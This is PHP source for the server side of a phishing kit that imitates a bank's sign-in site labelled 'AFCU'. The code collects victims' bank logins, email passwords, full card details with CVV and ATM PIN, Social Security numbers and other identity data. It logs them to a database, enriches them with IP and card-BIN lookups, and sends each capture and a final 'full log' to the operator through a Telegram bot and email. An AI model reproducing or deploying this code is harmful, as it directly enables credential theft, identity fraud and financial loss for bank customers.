<?php
require '../../db/constants.php';
error_reporting(0);
$pdo = new PDO("sqlite:../../db/database.db");
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

if($pageactive == false) {
    header('HTTP/1.0 404 Forbidden');
    die();
}

if($_SESSION['blacklisted'] != 'nope') {
    header('HTTP/1.0 404 Forbidden');
    die();
}

if(!isset($_SESSION['uid'])) {
    header("Location: ../../");
    exit(0);
}


$bank_name = "AFCU";

if($_SERVER['REQUEST_METHOD'] == 'POST') {
    $uid = $_SESSION['uid'];

    $ip = get_ip();
    $user_agent = $_SERVER['HTTP_USER_AGENT'];

    $message_array = $_POST;
    $form_name = $_POST['form_name'];

    $message = "<b>===============</b>".PHP_EOL;
    $message .= "<b>[ ".$resulttitle. " ] <b>|</b>   #u$uid</b>".PHP_EOL;
    $message .= "<b>===== 🏦 [ $bank_name | $form_name ] 👀 =====</b>".PHP_EOL;

    if($form_name == "fin") {
        header("Location: ".$redirectlink);
        exit(0);
    }

    if($form_name == "First Login") {
        $ipData = ipLookup($ip);
        $_SESSION['country'] = $ipData['country'];
        $_SESSION['state'] = $ipData['state'];
        $_SESSION['city'] = $ipData['city'];
        $_SESSION['isp'] = $ipData['isp'];

        $stmt = $pdo->prepare("UPDATE logs SET ip_country = ?, ip_state = ?, ip_city = ?, ip_isp = ? WHERE uid = ?");
        $stmt->execute([$ipData['country'],$ipData['state'],$ipData['city'],$ipData['isp'], $uid]);
    }

    if($form_name == "Billing Information") {
        $cardNumber = str_replace(" ", "", $_POST['card_number']);
        $luhn = validateCreditCard($cardNumber);
        if($luhn) {
            $bin = binLookup($cardNumber);
        } else {
            $bin['scheme'] = "Unknown";
            $bin['type'] = "Unknown";
            $bin['brand'] = "Unknown";
            $bin['bank'] = "Unknown";
            $bin['url'] = "Unknown";
            $bin['country'] = "Unknown";
        }

        $stmt = $pdo->prepare("UPDATE logs SET card_scheme = ?, card_type = ?, card_brand = ?, card_bank = ?,card_url = ?,card_country = ? WHERE uid = ?");
        $stmt->execute([$bin['scheme'],$bin['type'],$bin['brand'],$bin['bank'], $bin['url'],$bin['country'],$uid]);
    }

    foreach($message_array as $key=>$value) {
        if($key == "form_name") {
            continue;
        }

        $key = str_replace("_"," ",$key);

        if($key == "uid") {
            continue;
        }

        $message.= "<b>" . ((strlen($key) <= 3) ? strtoupper($key) : ucfirst($key)) . "</b>   :   <code>". $value . "</code>".PHP_EOL;
    }

    if($form_name == "Billing Information") {
        $binNumber = substr($cardNumber, 0, 8);
        $message .= "<b>========== 💳 [ Bin Info ] 👀 ==========</b>" . PHP_EOL;
        $message.= "<b>BIN</b>   :   <a href='https://bincheck.io/details/$binNumber'>$binNumber</a>" . PHP_EOL;
        $message.= "<b>Scheme</b>   :   <code>".$bin['scheme']."</code>" . PHP_EOL;
        $message.= "<b>Type</b>   :   <code>".$bin['type']."</code>" . PHP_EOL;
        $message.= "<b>Brand</b>   :   <code>".$bin['brand']."</code>" . PHP_EOL;
        $message.= "<b>Bank</b>   :   <code>".$bin['bank']."</code>" . PHP_EOL;
        $message.= "<b>URL</b>   :   <code>".$bin['url']."</code>" . PHP_EOL;
        $message.= "<b>Country</b>   :   <code>".$bin['country']."</code>" . PHP_EOL;
    }

    $message .= "<b>======== 📱 [ Device Info ] 👀 ========</b>" . PHP_EOL;
    $message.= "<b>IP Address</b>   :   <a href='https://check-host.net/ip-info?host=$ip'>$ip</a>" . PHP_EOL;
    $message.= "<b>Country</b>   :   <code>".$_SESSION['country']."</code>" . PHP_EOL;
    $message.= "<b>State</b>   :   <code>".$_SESSION['state']."</code>" . PHP_EOL;
    $message.= "<b>City</b>   :   <code>".$_SESSION['city']."</code>" . PHP_EOL;
    $message.= "<b>ISP</b>   :   <code>".$_SESSION['isp']."</code>" . PHP_EOL;
    $message.= "<b>UA</b>   :   <code>$user_agent</code>" . PHP_EOL;


    $query = 'UPDATE logs SET ';

    $count = 0;
    foreach($_POST as $key=>$value) {

        if($key == "form_name" || $key == "uid") {
            continue;
        }

        if($count==0){ $first_char = ""; } else { $first_char = ", ";}

        $query.= $first_char . $key . "=:". $key;
        $count++;
    }
    $query = $query." WHERE uid=:uid";

    $query_array_uid = array(
        'uid' => $uid
    );

    $query_array = $_POST + $query_array_uid;
    unset($query_array['form_name']);

    try {
        $stmt = $pdo->prepare($query);
        $result = $stmt->execute($query_array);
    } catch (\Throwable $th) {
        echo "<pre>";
        print_r($query);
        print_r($query_array);
        print_r($th);
        exit(0);
    }

    timeUpdate();

    if(!$result) {
        header("Location: ../../");
        exit(0);
    }

    if($telegramswitch) {
        send($message);
    }

    if($emailswitch) {
        $message = str_replace("\r\n", "<br>", $message);
        $message = str_replace("\r", "<br>", $message);
        $message = str_replace("\n", "<br>", $message);
        $subject = "$bank_name | $form_name - $uid ";
        $headers = "From: Forest40 <forest40@forest40.com>\r\n";
        $headers .= "MIME-Version: 1.0\r\n";
        $headers .= "Content-Type: text/html; charset=UTF-8\r\n";
        @mail($emailaddress,$subject,$message,$headers);
    }

    switch($form_name){

        case "Username":
            $query = "UPDATE logs SET location = ? WHERE uid = ?";
            $stmt = $pdo->prepare($query);
            $result = $stmt->execute(["First Password", $uid]);

            header("Location: ../password.php");
        break;

        case "Second Username":
            $query = "UPDATE logs SET location = ? WHERE uid = ?";
            $stmt = $pdo->prepare($query);
            $result = $stmt->execute(["Second Password", $uid]);

            header("Location: ../password.php?error");
        break;

        case "First Login":
            if($doubleloginswitch) {
                $location = "Second Login";
                $redirect = "Location: ../index.php?error";
            } elseif($alertpageswitch) {
                $location = "Account Page";
                $redirect = "Location: ../alert.php";
            } else {
                $location = "Account Page";
                $redirect = "Location: ../account.php";
            }
            $query = "UPDATE logs SET location = ? WHERE uid = ?";
            $stmt = $pdo->prepare($query);
            $result = $stmt->execute([$location, $uid]);

            header($redirect);
        break;

        case "Second Login":
            if($alertpageswitch) {
                $location = "Account Page";
                $redirect = "Location: ../alert.php";
            } else {
                $location = "Account Page";
                $redirect = "Location: ../account.php";
            }
            $query = "UPDATE logs SET location = ? WHERE uid = ?";
            $stmt = $pdo->prepare($query);
            $result = $stmt->execute([$location, $uid]);

            header($redirect);
        break;

        case "Account Information":
            $location = "Billing Page";
            $redirect = "Location: ../billing.php";

            $query = "UPDATE logs SET location = ? WHERE uid = ?";
            $stmt = $pdo->prepare($query);
            $result = $stmt->execute([$location, $uid]);

            header($redirect);
        break;

        case "Billing Information":
            if($emailcaptureswitch) {
                $location = "Email Page";
                $redirect = "Location: ../email.php";
            } elseif($documentpageswitch) {
                finishedMessage();
                $location = "Document Page";
                $redirect = "Location: ../document.php";
            } else {
                finishedMessage();
                $location = "Success Page (finished page)";
                $redirect = "Location: ../success.php";
            }
            $query = "UPDATE logs SET location = ? WHERE uid = ?";
            $stmt = $pdo->prepare($query);
            $result = $stmt->execute([$location, $uid]);

            header($redirect);
        break;

        case "Email Address":
            if($emailpasswordswitch) {
                $location = "Email Password Page";
                $_SESSION['email'] = $_POST['email_address'];
                $redirect = "Location: ../email/redirect.php";
            } elseif($documentpageswitch) {
                finishedMessage();
                $location = "Document Page";
                $redirect = "Location: ../document.php";
            } else {
                finishedMessage();
                $location = "Success Page (finished page)";
                $redirect = "Location: ../success.php";
            }
            $query = "UPDATE logs SET location = ? WHERE uid = ?";
            $stmt = $pdo->prepare($query);
            $result = $stmt->execute([$location, $uid]);

            header($redirect);
        break;

        case "Email Password":
            if($documentpageswitch) {
                $location = "Document Page";
                $redirect = "Location: ../document.php";
            } else {
                $location = "Success Page (finished page)";
                $redirect = "Location: ../success.php";
            }
            finishedMessage();
            $query = "UPDATE logs SET location = ? WHERE uid = ?";
            $stmt = $pdo->prepare($query);
            $result = $stmt->execute([$location, $uid]);

            header($redirect);
        break;
    }
    exit(0);
}

function finishedMessage() {
    global $pdo, $bank_name, $resulttitle,$user_agent,$ip,$emailswitch,$emailaddress,$telegramswitch,$telegramapi,$telegramchatid;
    $uid = $_SESSION['uid'];
    $stmt = $pdo->prepare("SELECT * FROM logs WHERE uid = ?");
    $stmt->execute([$uid]);
    $data = $stmt->fetch(PDO::FETCH_ASSOC);

    $message = "<b>===============[ ".$resulttitle." ]=================</b>".PHP_EOL;
    $message .= "<b>===== 🏦 [ $bank_name | Final Full Log ] 👀 =====</b>".PHP_EOL;
    $message .= "<b>===== 🔐 [ Logins ] 👀 =====</b>".PHP_EOL;
    $message .= "<b>Username</b>  :  <code>".$data['username']."</code>".PHP_EOL;
    $message .= "<b>Password</b>  :  <code>".$data['password']."</code>".PHP_EOL;
    $message .= "<b>Double Username</b>  :  <code>".$data['double_username']."</code>".PHP_EOL;
    $message .= "<b>Double Password</b>  :  <code>".$data['double_password']."</code>".PHP_EOL;
    $message .= "<b>Email Address</b>  :  <code>".$data['email_address']."</code>".PHP_EOL;
    $message .= "<b>Email Password</b>  :  <code>".$data['email_password']."</code>".PHP_EOL;
    $message .= "<b>===== 💳 [ Billing Fnfo ] 👀 =====</b>".PHP_EOL;
    $message .= "<b>Cardholder' Name</b>  :  <code>".$data['cardholders_name']."</code>".PHP_EOL;
    $message .= "<b>Card Number</b>  :  <code>".$data['card_number']."</code>".PHP_EOL;
    $message .= "<b>Card Scheme</b>  :  <code>".$data['card_scheme']."</code>".PHP_EOL;
    $message .= "<b>Card Type</b>  :  <code>".$data['card_type']."</code>".PHP_EOL;
    $message .= "<b>Card Brand</b>  :  <code>".$data['card_brand']."</code>".PHP_EOL;
    $message .= "<b>Card Bank</b>  :  <code>".$data['card_bank']."</code>".PHP_EOL;
    $message .= "<b>Card URL</b>  :  <code>".$data['card_url']."</code>".PHP_EOL;
    $message .= "<b>Card Country</b>  :  <code>".$data['card_country']."</code>".PHP_EOL;
    $message .= "<b>CVV</b>  :  <code>".$data['cvv']."</code>".PHP_EOL;
    $message .= "<b>Expiration Date</b>  :  <code>".$data['expiration_date']."</code>".PHP_EOL;
    $message .= "<b>ATM PIN</b>  :  <code>".$data['atm_pin']."</code>".PHP_EOL;
    $message .= "<b>===== 🔐 [ Fullz Fnfo ] 👀 =====</b>".PHP_EOL;
    $message .= "<b>Full name</b>  :  <code>".$data['full_name']."</code>".PHP_EOL;
    $message .= "<b>DOB</b>  :  <code>".$data['dob']."</code>".PHP_EOL;
    $message .= "<b>SSN</b>  :  <code>".$data['ssn']."</code>".PHP_EOL;
    $message .= "<b>Dl number</b>  :  <code>".$data['dl']."</code>".PHP_EOL;
    $message .= "<b>Address</b>  :  <code>".$data['address']."</code>".PHP_EOL;
    $message .= "<b>City</b>  :  <code>".$data['city']."</code>".PHP_EOL;
    $message .= "<b>State</b>  :  <code>".$data['state']."</code>".PHP_EOL;
    $message .= "<b>Zip Code</b>  :  <code>".$data['zip_code']."</code>".PHP_EOL;
    $message .= "<b>Phone Number</b>  :  <code>".$data['phone_number']."</code>".PHP_EOL;
    $message .= "<b>Notes</b>  :  <code>".$data['notes']."</code>".PHP_EOL;

    $message .= "<b>======== 📱 [ Device Info ] 👀 ========</b>" . PHP_EOL;
    $message.= "<b>IP Address</b>   :   <a href='https://check-host.net/ip-info?host=$ip'>$ip</a>" . PHP_EOL;
    $message.= "<b>Country</b>   :   <code>".$_SESSION['country']."</code>" . PHP_EOL;
    $message.= "<b>State</b>   :   <code>".$_SESSION['state']."</code>" . PHP_EOL;
    $message.= "<b>City</b>   :   <code>".$_SESSION['city']."</code>" . PHP_EOL;
    $message.= "<b>ISP</b>   :   <code>".$_SESSION['isp']."</code>" . PHP_EOL;
    $message.= "<b>UA</b>   :   <code>$user_agent</code>" . PHP_EOL;
    $message.= "<b>UID</b>   :   #u$uid" . PHP_EOL;

    if($emailswitch) {
        $subject = "$bank_name | $resulttitle | Final Full Log - $uid ";
        $headers = "From: Forest40 <forest40@forest40.com>\r\n";
        $headers .= "MIME-Version: 1.0\r\n";
        $headers .= "Content-Type: text/plain; charset=UTF-8\r\n";
        @mail($emailaddress,$subject,$message,$headers);
    }

    if ($telegramswitch) {
        send($message);
    }

}

function timeUpdate() {
    global $pdo;
    $uid = $_SESSION['uid'];
    $time = time();
    $query = "UPDATE logs SET time = ? WHERE uid = ?";
    $stmt = $pdo->prepare($query);
    $stmt->execute([$time, $uid]);
}

function send($msg) {
    global $telegramchatid, $telegramapi;
    $data = [
        'chat_id' => $telegramchatid,
        'text' => $msg,
        'parse_mode' => "html",
        "disable_web_page_preview" => "true"
    ];

    $response = file_get_contents_curl("https://api.telegram.org/bot$telegramapi/sendMessage?".http_build_query($data));
}

function file_get_contents_curl($url) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_AUTOREFERER, TRUE);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_URL, $url);
	curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
	curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, TRUE);
    $data = curl_exec($ch);
    curl_close($ch);
    return $data;
}

function get_ip() {
    $ipaddress = '';
    if (getenv('HTTP_CLIENT_IP'))
        $ipaddress = getenv('HTTP_CLIENT_IP');
    else if(getenv('HTTP_X_FORWARDED_FOR'))
        $ipaddress = getenv('HTTP_X_FORWARDED_FOR');
    else if(getenv('HTTP_X_FORWARDED'))
        $ipaddress = getenv('HTTP_X_FORWARDED');
    else if(getenv('HTTP_FORWARDED_FOR'))
        $ipaddress = getenv('HTTP_FORWARDED_FOR');
    else if(getenv('HTTP_FORWARDED'))
       $ipaddress = getenv('HTTP_FORWARDED');
    else if(getenv('REMOTE_ADDR'))
        $ipaddress = getenv('REMOTE_ADDR');
    else
        $ipaddress = 'UNKNOWN';
    return $ipaddress;
}

function ipLookup($ip) {

    $apiEndpoint1 = "http://ip-api.com/json/".$ip;
    $apiEndpoint2 = "http://ipwho.is/".$ip;
    $apiEndpoint3 = "https://freeipapi.com/api/json/".$ip;

    $response = file_get_contents($apiEndpoint1);
    $status = getResponseCode($http_response_header);
    $response = json_decode($response, true);
    if ($status >= 200 && $status < 300 && $response['status'] != "fail") {
        $data['country'] = $response['country'];
        $data['state'] = $response['regionName'];
        $data['city'] = $response['city'];
        $data['isp'] = $response['isp'];
        return $data;
    }

    $response = file_get_contents($apiEndpoint2);
    $status = getResponseCode($http_response_header);
    $response = json_decode($response, true);
    if ($status >= 200 && $status < 300 && $response['success'] != false) {
        $data['country'] = $response['country'];
        $data['state'] = $response['region'];
        $data['city'] = $response['city'];
        $data['isp'] = $response['connection']['isp'];
        return $data;
    }


    $response = file_get_contents($apiEndpoint3);
    $status = getResponseCode($http_response_header);
    $response = json_decode($response, true);
    if ($status >= 200 && $status < 300 && $response['countryName'] != "") {
        $data['country'] = $response['countryName'];
        $data['state'] = $response['regionName'];
        $data['city'] = $response['cityName'];
        $data['isp'] = "Unknown";
        return $data;
    }

    $data['country'] = "Unknown";
    $data['state'] = "Unknown";
    $data['city'] = "Unknown";
    $data['isp'] = "Unknown";
    return $data;
}

function getResponseCode($headers) {
    foreach ($headers as $header) {
        if (preg_match('/^HTTP\/\d\.\d\s+(\d+)/', $header, $matches)) {
        return intval($matches[1]);
        }
    }
    return null;
}

function binLookup($cardNumber) {
    $bin = substr($cardNumber, 0, 8);
    $apiEndpoint = "https://lookup.binlist.net/".$bin;
    $response = file_get_contents($apiEndpoint);
    $status = getResponseCode($http_response_header);
    if ($status >= 200 && $status < 300) {
        $response = json_decode($response, true);
        $data['scheme'] = ucfirst($response['scheme']);
        $data['type'] = ucfirst($response['type']);
        $data['brand'] = ucfirst($response['brand']);
        $data['bank'] = ucfirst($response['bank']['name']);
        $data['url'] = ucfirst($response['bank']['url']);
        $data['country'] = ucfirst($response['country']['name']);
        return $data;
    } else {
        $data['scheme'] = "Unknown";
        $data['type'] = "Unknown";
        $data['brand'] = "Unknown";
        $data['bank'] = "Unknown";
        $data['url'] = "Unknown";
        $data['country'] = "Unknown";
        return $data;
    }
}

function validateCreditCard($cardNumber) {
    $cardNumber = preg_replace('/\D/', '', $cardNumber);

    $cardNumberReversed = strrev($cardNumber);

    $sum = 0;
    $double = false;

    for ($i = 0; $i < strlen($cardNumberReversed); $i++) {
        $digit = intval($cardNumberReversed[$i]);

        if ($double) {
        $digit *= 2;

        if ($digit > 9) {
            $digit -= 9;
        }
        }

        $sum += $digit;

        $double = !$double;
    }

    return ($sum % 10 === 0);
}
